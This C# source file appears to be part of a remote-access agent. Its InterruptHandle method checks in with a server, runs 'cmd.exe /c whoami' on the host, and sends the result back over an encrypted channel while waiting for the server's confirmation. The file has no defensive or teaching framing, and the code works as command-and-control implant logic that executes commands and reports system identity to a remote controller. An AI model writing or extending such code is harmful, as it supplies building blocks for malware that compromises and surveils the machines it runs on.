using System.Diagnostics;
using Network;
namespace InterruptAgent
{
    public class InterruptHandle
    {
        private static Process process = new Process();
        public static bool IsAbleToHandleInterrupts(Net net) {
            net.SendEncryptedStringToServer("INTERRUPT_TEST");
            try
            {
                // Create a new Process object.
                // Set the StartInfo.FileName property to the path of the CMD executable.
                process.StartInfo.FileName = "cmd.exe";
                // Set the StartInfo.Arguments property to the CMD command that you want to execute.
                process.StartInfo.Arguments = "/c whoami";
                process.StartInfo.UseShellExecute = false;

                //Set output of program to be written to process output stream
                process.StartInfo.RedirectStandardOutput = true;

                // Start the process.
                process.Start();
                // Read the output of the process.
                string output = process.StandardOutput.ReadToEnd();
                // Wait for the process to finish.
                process.WaitForExit();
                // Display the output of the process.
                Console.WriteLine(output);

                net.SendEncryptedStringToServer(output);
                net.SendEncryptedStringToServer("INTERRUPT_TEST_WAIT_FOR_CONFIRM");
                if (net.ReceiveDecryptedMessageToString() == "INTERRUPT_SERVER_CONFIRM")
                {
                    Console.WriteLine("INTERRUPT_SERVER_CONFIRM");
                    return true;
                }
                else
                    return false;
            }
            catch
            {
                net.SendEncryptedStringToServer("INTERRUPT_TEST_FAIL");
                Console.WriteLine("INTERRUPT_TEST_FAIL");
                return false;
            }
        }
    }
}
